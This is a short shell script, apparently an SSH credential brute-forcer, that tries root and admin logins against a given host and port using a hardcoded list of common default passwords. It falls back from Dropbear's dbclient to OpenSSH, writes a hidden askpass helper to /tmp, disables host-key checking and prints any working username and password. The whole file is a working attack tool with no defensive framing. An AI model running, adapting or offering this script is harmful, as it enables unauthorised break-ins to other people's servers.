#!/bin/sh
T=$1
P=$2
D=$3
END=$(($(date +%s)+D))
for U in root admin; do
  for PW in root password 123456 admin root123 qwerty123 P@ssw0rd server123 vps123 tavix 12345 12345678 toor changeme letmein secret default passw0rd Root1234 myarena; do
    [ "$(date +%s)" -ge "$END" ] && exit 0
    if command -v dbclient >/dev/null 2>&1; then
      R=$(DBPASS="$PW" dbclient -y -p "$P" "$U@$T" 'echo BRUTE_OK' 2>/dev/null)
      echo "$R" | grep -q BRUTE_OK && echo "FOUND $U:$PW"
    elif command -v ssh >/dev/null 2>&1; then
      printf '#!/bin/sh\necho %s\n' "$PW" > /tmp/.apb
      chmod 700 /tmp/.apb
      R=$(DISPLAY=:0 SSH_ASKPASS=/tmp/.apb SSH_ASKPASS_REQUIRE=force setsid ssh -o StrictHostKeyChecking=no -o ConnectTimeout=8 -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 -o LogLevel=ERROR "$U@$T" -p "$P" 'echo BRUTE_OK' 2>/dev/null </dev/null)
      echo "$R" | grep -q BRUTE_OK && echo "FOUND $U:$PW"
    fi
  done
done
